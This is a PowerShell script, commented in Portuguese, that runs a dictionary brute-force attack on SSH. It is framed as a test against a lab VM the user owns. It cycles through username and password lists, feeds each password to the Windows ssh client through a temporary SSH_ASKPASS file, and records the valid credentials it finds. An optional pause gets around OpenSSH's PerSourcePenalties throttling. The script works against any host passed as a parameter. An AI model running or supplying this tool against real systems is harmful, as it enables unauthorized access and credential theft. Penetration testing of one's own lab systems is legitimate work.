# =============================================================================
# brute_ssh.ps1 - Teste de forca bruta (dicionario) no SSH da VM de laboratorio
# usando o cliente ssh nativo do Windows (SSH_ASKPASS).
#
# USO SOMENTE NA VM DO LABORATORIO (192.168.56.10), de sua propriedade.
#
#   powershell -ExecutionPolicy Bypass -File brute_ssh.ps1 -Alvo 192.168.56.10 `
#       -Usuarios usuarios.txt -Senhas senhas.txt -Saida resultado.txt
# =============================================================================
param(
    [string]$Alvo = "192.168.56.10",
    [Parameter(Mandatory = $true)][string]$Usuarios,
    [Parameter(Mandatory = $true)][string]$Senhas,
    [string]$Saida = "brute_ssh_resultado.txt",
    [int]$PausaSeg = 0   # pausa entre tentativas (contorna o PerSourcePenalties do OpenSSH >= 9.8)
)

$askpass = Join-Path $env:TEMP "askpass_lab.cmd"
$env:SSH_ASKPASS_REQUIRE = "force"
$env:SSH_ASKPASS = $askpass
$env:DISPLAY = "lab:0"

$log = @("# Forca bruta SSH em $Alvo (pausa ${PausaSeg}s) a partir de $env:COMPUTERNAME - $(Get-Date -Format 'dd/MM/yyyy HH:mm:ss')", "")
$tentativas = 0; $achados = @()

foreach ($u in Get-Content $Usuarios | Where-Object { $_.Trim() }) {
    foreach ($p in Get-Content $Senhas | Where-Object { $_.Trim() }) {
        $tentativas++
        "@echo off`r`necho $p" | Set-Content -Encoding ascii $askpass
        $r = cmd /c "ssh -o StrictHostKeyChecking=no -o PreferredAuthentications=password -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 -o ConnectTimeout=5 $u@$Alvo `"id`" < NUL 2>&1"
        $txt = ($r -join " ")
        if ($txt -match "uid=") {
            $linha = "[SUCESSO] $u : $p  ->  $txt"; $achados += "$u : $p"
        } elseif ($txt -match "Permission denied") {
            $linha = "[falha]   $u : $p"
        } else {
            $linha = "[erro]    $u : $p  ->  $txt"
        }
        Write-Host $linha; $log += $linha
        if ($PausaSeg -gt 0) { Start-Sleep -Seconds $PausaSeg }
    }
}
Remove-Item $askpass -ErrorAction SilentlyContinue

$log += "", "Tentativas: $tentativas | Credenciais validas: $($achados.Count)"
$achados | ForEach-Object { $log += "  - $_" }
$log | Out-File -Encoding utf8 $Saida
Write-Host "`nTentativas: $tentativas | Credenciais validas: $($achados.Count) | Saida: $Saida"
